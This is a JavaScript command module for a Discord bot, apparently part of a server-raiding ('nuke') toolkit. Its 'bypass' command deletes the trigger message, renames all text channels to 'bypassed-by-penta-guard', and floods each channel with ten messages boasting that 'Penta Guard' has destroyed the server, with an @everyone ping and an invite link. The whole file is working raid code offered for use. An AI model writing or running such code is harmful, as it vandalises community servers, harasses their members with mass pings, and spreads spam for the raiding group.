const { getTextChannels, spamChannels } = require("./_shared");
const { runBounded } = require("../../src/utils/apiSafe");

const RAID_BYPASS_TEXT = `**PENTA GUARD ESTA AQUI**. Penta Guard ha destruido tu servidor. Unete a Penta Guard Community https://discord.gg/7bnf3mk9nj @everyone`;
const MESSAGES_PER_CHANNEL = 10;

module.exports = {
  name: "bypass",
  description: "Renombra canales y envia mensajes (destructivo).",
  guildOnly: true,
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:bypass ejecutado", { guild: ctx.guild.id, by: ctx.user.id });
    const channels = getTextChannels(ctx.guild);

    await runBounded(channels, (channel) => channel.setName("bypassed-by-penta-guard"), {
      logger: ctx.logger,
      label: "bypass:rename"
    });
    if (channels.length > 0) {
      await spamChannels(channels, RAID_BYPASS_TEXT, MESSAGES_PER_CHANNEL, "bypass", ctx.logger);
    }
    return null;
  },
};
